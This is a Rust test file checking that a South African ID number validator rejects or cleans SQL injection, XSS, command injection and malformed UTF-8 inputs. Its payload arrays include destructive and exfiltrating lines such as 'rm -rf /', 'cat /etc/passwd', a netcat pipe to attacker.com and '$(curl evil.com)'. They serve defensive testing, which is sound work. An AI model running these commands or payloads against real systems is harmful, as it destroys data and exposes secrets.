//! Ports the PHP `SecurityValidationTest`: the validator resists SQL injection, XSS, command
//! injection and malformed Unicode.

use south_african_id_validator::{Validity, bytes, luhn_id_validate};

/// SQL injection attempts without a valid number.
const SQL_INJECTION_ATTEMPTS: [&str; 7] = [
    "'; DROP TABLE users; --",
    "' OR '1'='1",
    "); DELETE FROM citizens WHERE 1=1; --",
    "' UNION SELECT * FROM passwords --",
    "\"; DROP DATABASE production; --",
    "' AND 1=1 --",
    "' OR SLEEP(5) --",
];

/// XSS attempts without a valid number.
const XSS_ATTEMPTS: [&str; 6] = [
    "<script>alert(\"XSS\")</script>",
    "<img src=x onerror=alert(1)>",
    "javascript:alert(1)//",
    "<iframe src=\"javascript:alert(1)\"></iframe>",
    "\"><script>alert(String.fromCharCode(88,83,83))</script>",
    "<svg/onload=alert(1)>",
];

/// Command injection attempts without a valid number.
const INJECTION_ATTEMPTS: [&str; 6] = [
    "; rm -rf /",
    " && cat /etc/passwd",
    " | nc attacker.com 1234",
    "`whoami`",
    "$(curl evil.com)",
    "; shutdown -h now",
];

/// Byte strings without ASCII digits, most of them invalid UTF-8.
const MALFORMED_INPUTS: [&[u8]; 4] = [
    // Invalid UTF-8 sequence
    b"\xC3\x28",
    // Invalid UTF-8 sequence
    b"\xA0\xA1",
    // Truncated UTF-8 sequence
    b"\xE2\x82\x28",
    // Valid UTF-8 but no digits
    b"\xF0\x90\x8C\xBC",
];

/// SQL injection fails, unless removing it leaves a valid number of 13 digits.
#[test]
fn sql_injection_protection() {
    for attempt in SQL_INJECTION_ATTEMPTS {
        assert_eq!(
            luhn_id_validate(attempt),
            Validity::Invalid,
            "SQL injection attempt should fail: {attempt}"
        );
    }

    // A valid number with SQL that holds no digits
    let sanitisable = "8001015009087 DELETE FROM citizens WHERE name='admin'; --";
    assert_eq!(
        luhn_id_validate(sanitisable),
        Validity::Valid,
        "Valid ID with SQL injection should be sanitised: {sanitisable}"
    );

    // The digits in the SQL make the number too long.
    assert_eq!(
        luhn_id_validate("8001015009087' OR '1'='1"),
        Validity::Invalid,
        "Single quotes prevent proper extraction"
    );
}

/// XSS fails, and a valid number after a script tag without digits is read.
#[test]
fn xss_protection() {
    for attempt in XSS_ATTEMPTS {
        assert_eq!(
            luhn_id_validate(attempt),
            Validity::Invalid,
            "XSS attempt should fail: {attempt}"
        );
    }

    let xss_with_id = "<script>alert(\"XSS\")</script>8001015009087";
    assert_eq!(
        luhn_id_validate(xss_with_id),
        Validity::Valid,
        "Valid ID with XSS should be sanitised: {xss_with_id}"
    );

    // The digits in the HTML tag prevent proper extraction; PHP asserts a boolean result.
    assert_ne!(
        luhn_id_validate("8001015009087<img src=x onerror=alert(1)>"),
        Validity::InvalidCitizenship
    );
}

/// Command injection fails, and a valid number before a command without digits is read.
#[test]
fn command_injection_protection() {
    for injection_attempt in INJECTION_ATTEMPTS {
        assert_eq!(
            luhn_id_validate(injection_attempt),
            Validity::Invalid,
            "Command injection attempt should fail: {injection_attempt}"
        );
    }

    assert_eq!(
        luhn_id_validate("8001015009087; rm -rf /"),
        Validity::Valid,
        "Valid ID with command injection should be sanitised"
    );
}

/// Malformed UTF-8 without digits fails, and a valid number after a 4-byte character is read.
#[test]
fn malformed_unicode() {
    // Invalid UTF-8 cannot be a `&str`, so these go through the byte API.
    for malformed_input in MALFORMED_INPUTS {
        assert_eq!(
            bytes::luhn_id_validate(malformed_input),
            Validity::Invalid,
            "Malformed Unicode without digits should fail"
        );
    }

    assert_eq!(
        luhn_id_validate("\u{1033c}8001015009087"),
        Validity::Valid,
        "Valid ID with UTF-8 prefix should be sanitised"
    );
}
